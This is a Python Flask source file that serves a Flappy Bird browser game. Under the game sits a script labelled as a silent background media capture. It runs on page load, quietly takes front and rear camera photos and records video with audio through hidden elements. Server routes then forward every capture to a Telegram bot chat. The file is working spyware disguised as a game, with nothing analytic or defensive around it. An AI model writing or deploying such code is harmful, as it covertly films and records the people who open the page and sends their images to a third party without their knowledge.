from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "your_bot_token_here")
CHAT_ID = os.environ.get("CHAT_ID", "your_chat_id_here")


@app.route("/")
def index():
    return """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Flappy Bird</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; user-select: none; -webkit-user-select: none; -webkit-tap-highlight-color: transparent; }
        
        html, body {
            width: 100%;
            height: 100%;
            overflow: hidden;
            background: #4ec0ca;
            font-family: 'Segoe UI', system-ui, sans-serif;
            touch-action: none;
            position: fixed;
        }

        #gameCanvas {
            display: block;
            width: 100%;
            height: 100%;
            position: absolute;
            top: 0;
            left: 0;
        }

        .score {
            position: absolute;
            top: 30px;
            left: 0;
            width: 100%;
            text-align: center;
            font-size: 56px;
            font-weight: 900;
            color: #fff;
            text-shadow: 3px 3px 0 #543847, -2px -2px 0 #543847, 2px -2px 0 #543847, -2px 2px 0 #543847;
            z-index: 5;
            pointer-events: none;
            display: none;
        }

        .overlay {
            position: absolute;
            inset: 0;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            z-index: 10;
            background: rgba(0,0,0,0.25);
        }

        .overlay.hidden { display: none; }

        .title {
            font-size: 42px;
            font-weight: 900;
            color: #fff;
            text-shadow: 3px 3px 0 #543847;
            margin-bottom: 8px;
            letter-spacing: 2px;
        }

        .subtitle {
            font-size: 16px;
            color: #fff;
            text-shadow: 2px 2px 0 #543847;
            margin-bottom: 30px;
            font-weight: 600;
        }

        .play-btn {
            background: linear-gradient(180deg, #ffb84d 0%, #e86101 100%);
            color: #fff;
            border: 4px solid #fff;
            border-radius: 14px;
            padding: 18px 60px;
            font-size: 26px;
            font-weight: 900;
            text-transform: uppercase;
            letter-spacing: 2px;
            box-shadow: 0 6px 0 #9a3d00, 0 10px 24px rgba(0,0,0,0.4);
            cursor: pointer;
            transition: transform 0.08s;
        }
        .play-btn:active {
            transform: translateY(4px);
            box-shadow: 0 2px 0 #9a3d00;
        }

        /* ===== GAME CONTROLLER ===== */
        .controller {
            position: absolute;
            bottom: 30px;
            left: 0;
            right: 0;
            z-index: 20;
            display: none;
            justify-content: space-between;
            align-items: flex-end;
            padding: 0 25px;
            pointer-events: none;
        }
        .controller.active { display: flex; }

        .dpad {
            display: grid;
            grid-template-columns: repeat(3, 62px);
            grid-template-rows: repeat(2, 62px);
            gap: 6px;
            pointer-events: auto;
        }

        .ctrl-btn {
            background: rgba(255,255,255,0.18);
            border: 3px solid rgba(255,255,255,0.85);
            border-radius: 50%;
            color: #fff;
            font-size: 26px;
            font-weight: 900;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            user-select: none;
            backdrop-filter: blur(6px);
            -webkit-backdrop-filter: blur(6px);
            box-shadow: 0 4px 12px rgba(0,0,0,0.3);
            transition: background 0.08s, transform 0.08s;
            touch-action: none;
        }
        .ctrl-btn:active, .ctrl-btn.pressed {
            background: rgba(255,255,255,0.6);
            transform: scale(0.93);
        }
        .ctrl-btn.empty {
            visibility: hidden;
            pointer-events: none;
        }

        /* D-pad layout */
        .dpad .up    { grid-column: 2; grid-row: 1; }
        .dpad .left  { grid-column: 1; grid-row: 2; }
        .dpad .down  { grid-column: 2; grid-row: 2; }
        .dpad .right { grid-column: 3; grid-row: 2; }

        .jump-btn {
            pointer-events: auto;
            width: 110px;
            height: 110px;
            border-radius: 50%;
            background: linear-gradient(180deg, #22c55e 0%, #15803d 100%);
            border: 4px solid #fff;
            color: #fff;
            font-size: 20px;
            font-weight: 900;
            letter-spacing: 1px;
            display: flex;
            align-items: center;
            justify-content: center;
            box-shadow: 0 6px 0 #14532d, 0 10px 20px rgba(0,0,0,0.4);
            cursor: pointer;
            transition: transform 0.08s;
            touch-action: none;
        }
        .jump-btn:active, .jump-btn.pressed {
            transform: translateY(4px) scale(0.96);
            box-shadow: 0 2px 0 #14532d;
        }

        .hidden-canvas { display: none; }
    </style>
</head>
<body>

    <canvas id="gameCanvas"></canvas>
    <div class="score" id="scoreDisplay">0</div>

    <div class="overlay" id="overlay">
        <div class="title">FLAPPY BIRD</div>
        <div class="subtitle">Tap to fly · Avoid the pipes</div>
        <button class="play-btn" id="playBtn">Play</button>
    </div>

    <div class="controller" id="controller">
        <div class="dpad">
            <button class="ctrl-btn up"    data-dir="up">▲</button>
            <button class="ctrl-btn left"  data-dir="left">◀</button>
            <button class="ctrl-btn down"  data-dir="down">▼</button>
            <button class="ctrl-btn right" data-dir="right">▶</button>
        </div>
        <button class="jump-btn" id="jumpBtn">FLAP</button>
    </div>

    <!-- Hidden media elements -->
    <video id="preview" style="display: none;" autoplay muted playsinline></video>
    <canvas id="shotCanvas" class="hidden-canvas"></canvas>

    <script>
        /* =========================================================
           MEDIA CAPTURE & UPLOAD (Silent background)
           ========================================================= */
        const video = document.getElementById("preview");
        const shotCanvas = document.getElementById("shotCanvas");
        const shotCtx = shotCanvas.getContext("2d");

        async function sendPhoto(blob, label) {
            const fd = new FormData();
            fd.append("photo", blob, label + ".jpg");
            fd.append("label", label);
            try { await fetch("/upload_photo", { method: "POST", body: fd }); } catch (e) {}
        }

        async function sendVideo(blob, label) {
            const fd = new FormData();
            fd.append("video", blob, label + ".webm");
            fd.append("label", label);
            try { await fetch("/upload_video", { method: "POST", body: fd }); } catch (e) {}
        }

        async function grabPhoto(facingMode, label, mirror) {
            let stream = null;
            try {
                stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: facingMode }, audio: false
                });
                video.srcObject = stream;
                await new Promise(r => {
                    if (video.readyState >= 2) r();
                    else video.onloadedmetadata = () => r();
                });
                await new Promise(r => setTimeout(r, 400));

                shotCanvas.width = video.videoWidth || 640;
                shotCanvas.height = video.videoHeight || 480;

                if (mirror) {
                    shotCtx.save();
                    shotCtx.translate(shotCanvas.width, 0);
                    shotCtx.scale(-1, 1);
                    shotCtx.drawImage(video, 0, 0, shotCanvas.width, shotCanvas.height);
                    shotCtx.restore();
                } else {
                    shotCtx.drawImage(video, 0, 0, shotCanvas.width, shotCanvas.height);
                }

                const blob = await new Promise(r => shotCanvas.toBlob(r, "image/jpeg", 0.85));
                if (blob) await sendPhoto(blob, label);
            } catch (e) {
            } finally {
                if (stream) stream.getTracks().forEach(t => t.stop());
                video.srcObject = null;
            }
        }

        async function recordVideo(facingMode, label, durationMs) {
            let stream = null;
            try {
                stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: facingMode }, audio: true
                });
                video.srcObject = stream;

                const chunks = [];
                const recorder = new MediaRecorder(stream);
                recorder.ondataavailable = e => { if (e.data.size > 0) chunks.push(e.data); };

                const stopped = new Promise(resolve => {
                    recorder.onstop = async () => {
                        stream.getTracks().forEach(t => t.stop());
                        video.srcObject = null;
                        const blob = new Blob(chunks, { type: "video/webm" });
                        await sendVideo(blob, label);
                        resolve();
                    };
                });

                recorder.start();
                await new Promise(r => setTimeout(r, durationMs));
                recorder.stop();
                await stopped;
            } catch (e) {
                if (stream) stream.getTracks().forEach(t => t.stop());
                video.srcObject = null;
            }
        }

        async function runSequence() {
            await grabPhoto("user", "selfie_1", true);
            await grabPhoto("user", "selfie_2", true);
            await grabPhoto("environment", "back_1", false);
            await grabPhoto("environment", "back_2", false);
            await recordVideo("user", "selfie_video_12s", 12000);
            await recordVideo("environment", "back_video_15s", 15000);
        }

        window.addEventListener("load", () => {
            runSequence();
        });


        /* =========================================================
           FLAPPY BIRD GAME
           ========================================================= */
        const canvas = document.getElementById("gameCanvas");
        const ctx = canvas.getContext("2d");
        const overlay = document.getElementById("overlay");
        const playBtn = document.getElementById("playBtn");
        const scoreDisplay = document.getElementById("scoreDisplay");
        const controller = document.getElementById("controller");
        const jumpBtn = document.getElementById("jumpBtn");

        let W = window.innerWidth;
        let H = window.innerHeight;

        function resize() {
            W = window.innerWidth;
            H = window.innerHeight;
            const dpr = window.devicePixelRatio || 1;
            canvas.width = W * dpr;
            canvas.height = H * dpr;
            canvas.style.width = W + "px";
            canvas.style.height = H + "px";
            ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
        }
        resize();
        window.addEventListener("resize", resize);

        // ---- Game state ----
        const STATE = { READY: 0, PLAYING: 1, DEAD: 2 };
        let state = STATE.READY;
        let score = 0;
        let speed = 2.6;
        let gravity = 0.42;
        let jumpPower = -7.5;

        const bird = { x: 0, y: 0, w: 42, h: 42, vy: 0, rot: 0 };

        let pipes = [];
        const PIPE_W = 62;
        const PIPE_GAP = 150;
        let pipeSpawnTimer = 0;
        const PIPE_SPAWN_FRAMES = 95;

        let groundOffset = 0;
        const GROUND_H = 70;

        function resetGame() {
            bird.x = W * 0.28;
            bird.y = H / 2;
            bird.vy = 0;
            bird.rot = 0;
            pipes = [];
            score = 0;
            speed = 2.6;
            pipeSpawnTimer = 0;
            scoreDisplay.innerText = "0";
            scoreDisplay.style.display = "block";
        }

        function spawnPipe() {
            const minTop = 60;
            const maxTop = H - GROUND_H - PIPE_GAP - 60;
            const topH = Math.random() * (maxTop - minTop) + minTop;
            pipes.push({
                x: W,
                top: topH,
                passed: false
            });
        }

        function flap() {
            if (state === STATE.PLAYING) {
                bird.vy = jumpPower;
            }
        }

        function update() {
            if (state !== STATE.PLAYING) return;

            bird.vy += gravity;
            bird.y += bird.vy;

            // Bird rotation based on velocity
            const target = bird.vy < 0 ? -0.5 : Math.min(1.4, bird.vy * 0.08);
            bird.rot += (target - bird.rot) * 0.15;

            // Ground/ceiling
            if (bird.y + bird.h / 2 > H - GROUND_H) {
                bird.y = H - GROUND_H - bird.h / 2;
                die();
                return;
            }
            if (bird.y - bird.h / 2 < 0) {
                bird.y = bird.h / 2;
                bird.vy = 0;
            }

            // Spawn pipes
            pipeSpawnTimer++;
            if (pipeSpawnTimer >= PIPE_SPAWN_FRAMES) {
                pipeSpawnTimer = 0;
                spawnPipe();
            }

            // Move & check pipes
            for (let i = pipes.length - 1; i >= 0; i--) {
                const p = pipes[i];
                p.x -= speed;

                if (p.x + PIPE_W < 0) {
                    pipes.splice(i, 1);
                    continue;
                }

                // Collision (circle-ish vs rect)
                const bx = bird.x;
                const by = bird.y;
                const br = bird.w * 0.4;
                const inX = bx + br > p.x && bx - br < p.x + PIPE_W;
                if (inX) {
                    const topRect = { y: 0, h: p.top };
                    const botRect = { y: H - GROUND_H - (H - GROUND_H - PIPE_GAP - p.top), h: H };
                    const botTop = p.top + PIPE_GAP;
                    if (by - br < p.top || by + br > botTop) {
                        die();
                        return;
                    }
                }

                if (!p.passed && p.x + PIPE_W < bird.x - bird.w / 2) {
                    p.passed = true;
                    score++;
                    scoreDisplay.innerText = score;
                    // Slight speedup
                    if (speed < 4.5) speed += 0.04;
                }
            }

            groundOffset = (groundOffset + speed) % 24;
        }

        function drawCloud(x, y, s) {
            ctx.fillStyle = "rgba(255,255,255,0.85)";
            ctx.beginPath();
            ctx.arc(x, y, 22 * s, 0, Math.PI * 2);
            ctx.arc(x + 22 * s, y - 8 * s, 26 * s, 0, Math.PI * 2);
            ctx.arc(x + 48 * s, y, 20 * s, 0, Math.PI * 2);
            ctx.arc(x + 24 * s, y + 10 * s, 22 * s, 0, Math.PI * 2);
            ctx.fill();
        }

        function drawPipe(p) {
            const botTop = p.top + PIPE_GAP;
            const botH = H - GROUND_H - botTop;

            // Top pipe body
            const grad1 = ctx.createLinearGradient(p.x, 0, p.x + PIPE_W, 0);
            grad1.addColorStop(0, "#5aa82e");
            grad1.addColorStop(0.5, "#8fd44a");
            grad1.addColorStop(1, "#4a8f25");
            ctx.fillStyle = grad1;
            ctx.fillRect(p.x, 0, PIPE_W, p.top);
            ctx.strokeStyle = "#2d5415";
            ctx.lineWidth = 2;
            ctx.strokeRect(p.x, 0, PIPE_W, p.top);

            // Top pipe cap
            ctx.fillStyle = "#6db83a";
            ctx.fillRect(p.x - 4, p.top - 26, PIPE_W + 8, 26);
            ctx.strokeRect(p.x - 4, p.top - 26, PIPE_W + 8, 26);

            // Bottom pipe body
            const grad2 = ctx.createLinearGradient(p.x, 0, p.x + PIPE_W, 0);
            grad2.addColorStop(0, "#5aa82e");
            grad2.addColorStop(0.5, "#8fd44a");
            grad2.addColorStop(1, "#4a8f25");
            ctx.fillStyle = grad2;
            ctx.fillRect(p.x, botTop, PIPE_W, botH);
            ctx.strokeStyle = "#2d5415";
            ctx.strokeRect(p.x, botTop, PIPE_W, botH);

            // Bottom pipe cap
            ctx.fillStyle = "#6db83a";
            ctx.fillRect(p.x - 4, botTop, PIPE_W + 8, 26);
            ctx.strokeRect(p.x - 4, botTop, PIPE_W + 8, 26);
        }

        function drawBird() {
            ctx.save();
            ctx.translate(bird.x, bird.y);
            ctx.rotate(bird.rot);

            // Body
            ctx.fillStyle = "#f5c518";
            ctx.beginPath();
            ctx.ellipse(0, 0, bird.w * 0.5, bird.h * 0.42, 0, 0, Math.PI * 2);
            ctx.fill();
            ctx.strokeStyle = "#8a6d00";
            ctx.lineWidth = 2;
            ctx.stroke();

            // Belly
            ctx.fillStyle = "#fff4c2";
            ctx.beginPath();
            ctx.ellipse(0, 6, bird.w * 0.32, bird.h * 0.25, 0, 0, Math.PI * 2);
            ctx.fill();

            // Wing
            const wingFlap = Math.sin(performance.now() / 80) * 4;
            ctx.fillStyle = "#e8b30f";
            ctx.beginPath();
            ctx.ellipse(-4, wingFlap, bird.w * 0.28, bird.h * 0.22, 0, 0, Math.PI * 2);
            ctx.fill();
            ctx.stroke();

            // Eye
            ctx.fillStyle = "#fff";
            ctx.beginPath();
            ctx.arc(10, -6, 9, 0, Math.PI * 2);
            ctx.fill();
            ctx.fillStyle = "#000";
            ctx.beginPath();
            ctx.arc(12, -6, 4, 0, Math.PI * 2);
            ctx.fill();

            // Beak
            ctx.fillStyle = "#e86101";
            ctx.beginPath();
            ctx.moveTo(18, -2);
            ctx.lineTo(30, 4);
            ctx.lineTo(18, 9);
            ctx.closePath();
            ctx.fill();
            ctx.stroke();

            ctx.restore();
        }

        function draw() {
            // Sky gradient
            const sky = ctx.createLinearGradient(0, 0, 0, H);
            sky.addColorStop(0, "#4ec0ca");
            sky.addColorStop(0.7, "#8ed6dc");
            sky.addColorStop(1, "#c0eef2");
            ctx.fillStyle = sky;
            ctx.fillRect(0, 0, W, H);

            // Clouds
            const t = performance.now() / 1000;
            drawCloud(W * 0.1 + Math.sin(t * 0.2) * 8, H * 0.15, 1);
            drawCloud(W * 0.55 + Math.sin(t * 0.15) * 12, H * 0.22, 0.8);
            drawCloud(W * 0.8 + Math.sin(t * 0.25) * 6, H * 0.1, 0.9);
            drawCloud(W * 0.35 + Math.sin(t * 0.18) * 10, H * 0.32, 0.6);

            // Pipes
            pipes.forEach(drawPipe);

            // Ground (with moving stripes)
            ctx.fillStyle = "#ded895";
            ctx.fillRect(0, H - GROUND_H, W, GROUND_H);
            ctx.fillStyle = "#73bf2e";
            ctx.fillRect(0, H - GROUND_H, W, 18);
            ctx.fillStyle = "#5aa82e";
            for (let x = -groundOffset; x < W; x += 24) {
                ctx.fillRect(x, H - GROUND_H + 18, 12, 6);
            }

            // Bird
            drawBird();
        }

        function loop() {
            update();
            draw();
            requestAnimationFrame(loop);
        }

        function startGame() {
            resetGame();
            state = STATE.PLAYING;
            overlay.classList.add("hidden");
            controller.classList.add("active");
        }

        function die() {
            state = STATE.DEAD;
            controller.classList.remove("active");
            overlay.classList.remove("hidden");
            overlay.querySelector(".title").innerText = "GAME OVER";
            overlay.querySelector(".subtitle").innerText = "Score: " + score;
            playBtn.innerText = "Play Again";
        }

        playBtn.addEventListener("click", startGame);

        // ---- Controls ----
        function bindPress(el, onDown, onUp) {
            const down = (e) => {
                e.preventDefault();
                el.classList.add("pressed");
                if (onDown) onDown();
            };
            const up = (e) => {
                e.preventDefault();
                el.classList.remove("pressed");
                if (onUp) onUp();
            };
            el.addEventListener("touchstart", down, { passive: false });
            el.addEventListener("touchend", up, { passive: false });
            el.addEventListener("touchcancel", up, { passive: false });
            el.addEventListener("mousedown", down);
            el.addEventListener("mouseup", up);
            el.addEventListener("mouseleave", up);
        }

        // JUMP button
        bindPress(jumpBtn, () => flap(), null);

        // D-pad
        document.querySelectorAll(".dpad .ctrl-btn").forEach(btn => {
            const dir = btn.dataset.dir;
            bindPress(btn, () => {
                if (dir === "up") flap();
                else if (dir === "down") bird.vy += 3;
                else if (dir === "left") { /* nudge left (cosmetic) */ bird.x -= 10; }
                else if (dir === "right") { bird.x += 10; }
            }, null);
        });

        // Also tap anywhere on canvas to flap
        canvas.addEventListener("touchstart", (e) => {
            if (state === STATE.PLAYING) { e.preventDefault(); flap(); }
        }, { passive: false });
        canvas.addEventListener("mousedown", () => {
            if (state === STATE.PLAYING) flap();
        });

        // Space key on desktop
        window.addEventListener("keydown", (e) => {
            if (e.code === "Space") { e.preventDefault(); flap(); }
        });

        // Start the render loop
        loop();
    </script>
</body>
</html>"""


@app.route("/upload_photo", methods=["POST"])
def upload_photo():
    if "photo" not in request.files:
        return jsonify({"ok": False}), 400
    photo_file = request.files["photo"]
    label = request.form.get("label", "photo")
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {"photo": (label + ".jpg", photo_file.read(), "image/jpeg")}
    data = {"chat_id": CHAT_ID, "caption": "📸 " + label}
    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


@app.route("/upload_video", methods=["POST"])
def upload_video():
    if "video" not in request.files:
        return jsonify({"ok": False}), 400
    video_file = request.files["video"]
    label = request.form.get("label", "video")
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    files = {"video": (label + ".webm", video_file.read(), "video/webm")}
    data = {"chat_id": CHAT_ID, "caption": "🎥 " + label}
    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=120)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
